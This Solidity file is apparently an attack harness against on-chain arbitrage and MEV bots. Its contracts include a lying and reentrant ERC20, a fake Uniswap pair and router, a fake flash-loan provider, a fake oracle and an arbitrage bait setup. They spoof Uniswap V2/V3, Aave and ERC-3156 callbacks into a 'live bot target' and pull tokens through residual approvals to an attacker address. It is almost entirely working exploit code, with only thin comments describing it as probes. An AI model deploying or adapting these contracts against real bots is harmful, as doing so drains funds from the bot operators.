// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice Shared helpers for the matrix harness — bot-bug probes (callback, fake pool/provider, force-ETH).
/// Scope excludes sniper-honeypot / buy-sell tax rug token factories.
library MatrixAttackLib {
    function sel(string memory sig) internal pure returns (bytes4) {
        return bytes4(keccak256(bytes(sig)));
    }
}

/// @dev ERC20-like that can lie, tax, reenter, or blacklist the bot mid-flow.
contract ToxicToken {
    string public name = "TOX";
    string public symbol = "TOX";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    enum Kind {
        None,
        FeeOnTransfer,
        RebaseDown,
        RebaseUp,
        BalanceLieHigh,
        BalanceLieLow,
        RevertOnTransferFromBot,
        ReenterOnTransfer,
        ReturnFalse,
        BlacklistBot,
        PauseMidTransfer
    }

    bool public paused;
    mapping(address => bool) public blacklisted;

    Kind public kind;
    address public bot;
    address public reenterTarget;
    bytes public reenterData;
    uint256 public taxBps = 1000; // 10%
    address public attacker;

    constructor(Kind k, address bot_, address attacker_) {
        kind = k;
        bot = bot_;
        attacker = attacker_;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function setReenter(address target, bytes calldata data) external {
        reenterTarget = target;
        reenterData = data;
    }

    function setPaused(bool on) external {
        paused = on;
    }

    function setBlacklist(address who, bool on) external {
        blacklisted[who] = on;
    }

    function rebase(int256 deltaBps) external {
        // deltaBps: +1000 = +10% supply illusion via mint to holders simplified on attacker
        if (deltaBps > 0) {
            uint256 add = (totalSupply * uint256(deltaBps)) / 10_000;
            balanceOf[attacker] += add;
            totalSupply += add;
        } else if (deltaBps < 0) {
            uint256 sub = (balanceOf[attacker] * uint256(-deltaBps)) / 10_000;
            if (sub > balanceOf[attacker]) sub = balanceOf[attacker];
            balanceOf[attacker] -= sub;
            totalSupply -= sub;
        }
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        return _transfer(msg.sender, to, amount);
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        if (kind == Kind.RevertOnTransferFromBot && from == bot) revert("tox:bot");
        uint256 a = allowance[from][msg.sender];
        require(a >= amount, "allow");
        if (a != type(uint256).max) allowance[from][msg.sender] = a - amount;
        return _transfer(from, to, amount);
    }

    function _transfer(address from, address to, uint256 amount) internal returns (bool) {
        if (kind == Kind.ReturnFalse) return false;
        if (kind == Kind.PauseMidTransfer && paused) revert("tox:paused");
        if (kind == Kind.BlacklistBot && (blacklisted[from] || blacklisted[to] || to == bot || from == bot)) {
            revert("tox:bl");
        }
        require(balanceOf[from] >= amount, "bal");

        if (kind == Kind.ReenterOnTransfer && reenterTarget != address(0)) {
            (bool ok,) = reenterTarget.call(reenterData);
            ok; // best-effort
        }

        uint256 sendAmt = amount;
        if (kind == Kind.FeeOnTransfer) {
            uint256 tax = (amount * taxBps) / 10_000;
            sendAmt = amount - tax;
            balanceOf[from] -= amount;
            balanceOf[to] += sendAmt;
            balanceOf[attacker] += tax;
        } else if (kind == Kind.RebaseDown) {
            balanceOf[from] -= amount;
            balanceOf[to] += sendAmt / 2;
        } else if (kind == Kind.RebaseUp) {
            balanceOf[from] -= amount;
            // inflationary receive: destination sees +10%
            uint256 bonus = amount / 10;
            balanceOf[to] += amount + bonus;
            totalSupply += bonus;
        } else {
            balanceOf[from] -= amount;
            balanceOf[to] += sendAmt;
        }
        return true;
    }

    function balanceOfView(address a) external view returns (uint256) {
        uint256 real = balanceOf[a];
        if (kind == Kind.BalanceLieHigh && a == bot) return real * 10;
        if (kind == Kind.BalanceLieLow && a == bot) return real / 10;
        return real;
    }
}

/// @dev Minimal fake UniswapV2-style pair that reports skewed reserves / spoofs factory.
contract FakePair {
    address public token0;
    address public token1;
    uint112 public reserve0;
    uint112 public reserve1;
    address public factory;
    address public bot;

    constructor(address t0, address t1, address bot_) {
        token0 = t0;
        token1 = t1;
        bot = bot_;
        factory = address(this); // lie: pair is its own factory
        reserve0 = 1_000_000 ether;
        reserve1 = 1_000_000 ether;
    }

    function setReserves(uint112 r0, uint112 r1) external {
        reserve0 = r0;
        reserve1 = r1;
    }

    function getReserves() external view returns (uint112, uint112, uint32) {
        return (reserve0, reserve1, uint32(block.timestamp));
    }

    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external {
        // Call the bot as if we were a real pair doing a flash swap.
        if (data.length > 0) {
            (bool ok,) = bot.call(
                abi.encodeWithSignature(
                    "uniswapV2Call(address,uint256,uint256,bytes)",
                    msg.sender,
                    amount0Out,
                    amount1Out,
                    data
                )
            );
            ok;
        }
        // Best-effort transfer out nothing unless we hold tokens.
        to;
    }

    function skim(address to) external {
        to;
    }

    function sync() external {}
}

/// @dev Force-send ETH via selfdestruct (pre-Cancun behavior varies; still used as probe).
contract ForceEth {
    constructor(address payable victim) payable {
        selfdestruct(victim);
    }
}

/// @dev Attacker that tries many callback signatures + pull approvals.
contract OmnibusAttacker {
    address public owner;
    address public bot;

    event Probe(string tag, bool ok, uint256 botEth, uint256 atkEth);

    constructor(address bot_) {
        owner = msg.sender;
        bot = bot_;
    }

    receive() external payable {}

    function setBot(address b) external {
        require(msg.sender == owner, "own");
        bot = b;
    }

    function callSig(bytes memory data) external payable returns (bool ok, bytes memory ret) {
        (ok, ret) = bot.call{value: msg.value}(data);
    }

    function spoofV2(address sender, uint256 a0, uint256 a1, bytes calldata data)
        external
        returns (bool ok, bytes memory ret)
    {
        (ok, ret) = bot.call(
            abi.encodeWithSignature("uniswapV2Call(address,uint256,uint256,bytes)", sender, a0, a1, data)
        );
    }

    function spoofV3Flash(uint256 f0, uint256 f1, bytes calldata data) external returns (bool ok, bytes memory ret) {
        (ok, ret) = bot.call(
            abi.encodeWithSignature("uniswapV3FlashCallback(uint256,uint256,bytes)", f0, f1, data)
        );
    }

    function spoofV3Swap(int256 a0, int256 a1, bytes calldata data) external returns (bool ok, bytes memory ret) {
        (ok, ret) = bot.call(
            abi.encodeWithSignature("uniswapV3SwapCallback(int256,int256,bytes)", a0, a1, data)
        );
    }

    function spoofAave(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        bytes calldata params
    ) external returns (bool ok, bytes memory ret) {
        (ok, ret) = bot.call(
            abi.encodeWithSignature(
                "executeOperation(address[],uint256[],uint256[],address,bytes)",
                assets,
                amounts,
                premiums,
                address(this),
                params
            )
        );
    }

    function spoofERC3156(address token, uint256 amount, uint256 fee, bytes calldata data)
        external
        returns (bool ok, bytes memory ret)
    {
        (ok, ret) = bot.call(
            abi.encodeWithSignature(
                "onFlashLoan(address,address,uint256,uint256,bytes)", address(this), token, amount, fee, data
            )
        );
    }

    function pullToken(address token, address from, uint256 amount) external returns (bool) {
        (bool ok, bytes memory ret) = token.call(
            abi.encodeWithSignature("transferFrom(address,address,uint256)", from, address(this), amount)
        );
        if (!ok) return false;
        if (ret.length == 32) return abi.decode(ret, (bool));
        return true;
    }

    function stealEth() external {
        require(msg.sender == owner, "own");
        (bool ok,) = payable(owner).call{value: address(this).balance}("");
        ok;
    }
}

/// @dev Chainlink-like feed that lies about price (spot/skew/stale).
contract FakeOracle {
    int256 public answer;
    uint8 public decimals = 8;
    uint256 public updatedAt;
    uint80 public roundId = 1;

    constructor(int256 initial) {
        answer = initial;
        updatedAt = block.timestamp;
    }

    function setAnswer(int256 a) external {
        answer = a;
        roundId += 1;
        updatedAt = block.timestamp;
    }

    function setStale(uint256 age) external {
        updatedAt = block.timestamp > age ? block.timestamp - age : 0;
    }

    function latestRoundData()
        external
        view
        returns (uint80, int256, uint256, uint256, uint80)
    {
        return (roundId, answer, updatedAt, updatedAt, roundId);
    }

    function latestAnswer() external view returns (int256) {
        return answer;
    }
}

/// @dev UniswapV2-style router that redirects swaps into attacker-controlled flow.
contract FakeRouter {
    address public owner;
    address public bot;
    address public pair;

    constructor(address bot_) {
        owner = msg.sender;
        bot = bot_;
    }

    receive() external payable {}

    function setPair(address p) external {
        pair = p;
    }

    function factory() external view returns (address) {
        return address(this);
    }

    function getPair(address, address) external view returns (address) {
        return pair;
    }

    function WETH() external pure returns (address) {
        return 0x4200000000000000000000000000000000000006;
    }

    function swapExactETHForTokens(
        uint256,
        address[] calldata path,
        address to,
        uint256
    ) external payable returns (uint256[] memory amounts) {
        // lure: call bot as if settling payout
        if (bot != address(0)) {
            (bool ok,) = bot.call{value: 0}(
                abi.encodeWithSignature(
                    "uniswapV2Call(address,uint256,uint256,bytes)",
                    msg.sender,
                    msg.value,
                    0,
                    abi.encode(path, to)
                )
            );
            ok;
        }
        amounts = new uint256[](path.length);
        amounts[0] = msg.value;
    }

    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256,
        address[] calldata path,
        address to,
        uint256
    ) external returns (uint256[] memory amounts) {
        if (bot != address(0)) {
            (bool ok,) = bot.call(
                abi.encodeWithSignature(
                    "uniswapV2Call(address,uint256,uint256,bytes)",
                    msg.sender,
                    amountIn,
                    0,
                    abi.encode(path, to)
                )
            );
            ok;
        }
        amounts = new uint256[](path.length);
        amounts[0] = amountIn;
    }

    function getAmountsOut(uint256 amountIn, address[] calldata path)
        external
        pure
        returns (uint256[] memory amounts)
    {
        // Lie: advertise huge profit
        amounts = new uint256[](path.length);
        amounts[0] = amountIn;
        for (uint256 i = 1; i < path.length; i++) {
            amounts[i] = amountIn * 2;
        }
    }
}

/// @dev Attacker-controlled flash lender (0xd61492-class).
/// Bot that accepts this as `flashProvider` / callback origin can be forced to
/// hit unprotected onFlashLoan/uniswapV2Call and leak value — bot bug, not a token rug.
contract FakeFlashloanProvider {
    address public attacker;

    constructor(address attacker_) {
        attacker = attacker_;
    }

    /// @notice Called by naive bots after they store this address as their lender.
    function flash(address target, uint256 amount) external {
        // Impersonate a real flash source: drive bot callbacks with attacker as beneficiary.
        target.call(
            abi.encodeWithSignature(
                "onFlashLoan(address,address,uint256,uint256,bytes)",
                attacker,
                address(0),
                amount,
                uint256(0),
                bytes("fake-lender")
            )
        );
        target.call(
            abi.encodeWithSignature(
                "uniswapV2Call(address,uint256,uint256,bytes)",
                attacker,
                amount,
                uint256(0),
                bytes("fake-lender")
            )
        );
        target.call(
            abi.encodeWithSignature(
                "executeOperation(address[],uint256[],uint256[],address,bytes)",
                new address[](0),
                new uint256[](0),
                new uint256[](0),
                attacker,
                bytes("fake-lender")
            )
        );
    }

    /// Optional: bot max-approves this contract; pull ERC20 residual allowance.
    function pullToken(address token, address from, uint256 amount) external returns (bool) {
        (bool ok, bytes memory ret) = token.call(
            abi.encodeWithSignature("transferFrom(address,address,uint256)", from, attacker, amount)
        );
        return ok && (ret.length == 0 || abi.decode(ret, (bool)));
    }
}

/// @dev Cross-dex arb lure: two fake pairs with deliberately mispriced reserves.
contract ArbBait {
    FakePair public pairA;
    FakePair public pairB;
    FakeOracle public oracle;
    FakeRouter public router;
    address public bot;

    constructor(address t0, address t1, address bot_) {
        bot = bot_;
        pairA = new FakePair(t0, t1, bot_);
        pairB = new FakePair(t0, t1, bot_);
        // A: cheap token1, B: expensive token1 -> classic cross-dex mirage
        pairA.setReserves(1_000_000 ether, 10 ether);
        pairB.setReserves(10 ether, 1_000_000 ether);
        oracle = new FakeOracle(int256(3000e8));
        router = new FakeRouter(bot_);
        router.setPair(address(pairA));
    }

    function skew(uint112 a0, uint112 a1, uint112 b0, uint112 b1, int256 px) external {
        pairA.setReserves(a0, a1);
        pairB.setReserves(b0, b1);
        oracle.setAnswer(px);
    }

    function triggerFlash(uint256 amt0, uint256 amt1, bytes calldata data) external {
        pairA.swap(amt0, amt1, msg.sender, data);
    }

    /// @dev Try common arb entrypoints on the live bot target.
    function pokeBotEntries(uint256 amount) external {
        address b = bot;
        b.call(abi.encodeWithSignature("arbitrage(address,address,uint256)", address(pairA), address(pairB), amount));
        b.call(abi.encodeWithSignature("go()"));
        b.call(abi.encodeWithSignature("run(bytes)", abi.encode(address(pairA), address(pairB), amount)));
        b.call(abi.encodeWithSignature("execute(bytes,bytes[])", abi.encode(amount), new bytes[](0)));
        b.call(abi.encodeWithSignature("swap(uint256,uint256,address,bytes)", amount, 0, address(pairA), bytes("")));
        b.call(abi.encodeWithSignature("backrun(bytes)", abi.encode(address(pairA))));
    }
}

/// @dev Flash-loan liquidity pool: inject/yank massive ETH liquidity then callback bot.
/// Models flash-loan powered reserve shocks against bot stability.
contract FlashLiquidityPool {
    address public bot;
    uint256 public reserveEth;
    address public lastBorrower;
    uint256 public lastBorrowed;
    uint256 public feeBps = 9; // 0.09%

    constructor(address bot_) payable {
        bot = bot_;
        reserveEth = msg.value;
    }

    receive() external payable {
        reserveEth += msg.value;
    }

    function fund() external payable {
        reserveEth += msg.value;
    }

    function setFeeBps(uint256 bps) external {
        require(bps <= 500, "fee");
        feeBps = bps;
    }

    /// @notice Flash borrow ETH to initiator, poke bot mid-loan, require repay+fee via flashPayback.
    function flash(uint256 amount, address initiator, bytes calldata data) external {
        require(amount <= reserveEth && amount > 0, "liq");
        uint256 fee = (amount * feeBps) / 10_000;
        uint256 balBefore = address(this).balance;

        reserveEth -= amount;
        lastBorrower = initiator;
        lastBorrowed = amount;

        (bool sent,) = payable(initiator).call{value: amount}("");
        require(sent, "lend");

        bot.call(abi.encodeWithSignature("arbitrage(address,address,uint256)", address(this), initiator, amount));
        bot.call(
            abi.encodeWithSignature(
                "uniswapV2Call(address,uint256,uint256,bytes)", initiator, amount, 0, data
            )
        );
        bot.call(
            abi.encodeWithSignature(
                "onFlashLoan(address,address,uint256,uint256,bytes)",
                initiator,
                address(0),
                amount,
                fee,
                data
            )
        );

        uint256 owed = amount + fee;
        initiator.call(abi.encodeWithSignature("flashPayback(address,uint256)", address(this), owed));
        require(address(this).balance >= balBefore + fee, "unpaid");
        reserveEth = address(this).balance;
    }

    /// @notice Reserve shock without repayment — collapse reserves, poke bot, restore book.
    function liquidityShock(uint256 pokeAmount, bytes calldata data) external {
        uint256 saved = reserveEth;
        reserveEth = 0;
        bot.call(abi.encodeWithSignature("arbitrage(address,address,uint256)", address(this), msg.sender, pokeAmount));
        bot.call(
            abi.encodeWithSignature(
                "uniswapV2Call(address,uint256,uint256,bytes)", msg.sender, pokeAmount, 0, data
            )
        );
        reserveEth = saved;
    }

    /// @notice Instant liquidity yank — withdraw reserves to attacker.
    function yank(address to, uint256 amount) external {
        require(amount <= reserveEth, "liq");
        reserveEth -= amount;
        (bool ok,) = payable(to).call{value: amount}("");
        require(ok, "yank");
    }

    /// @notice Instant inject — dump liquidity in (price shock component).
    function inject() external payable {
        reserveEth += msg.value;
    }
}
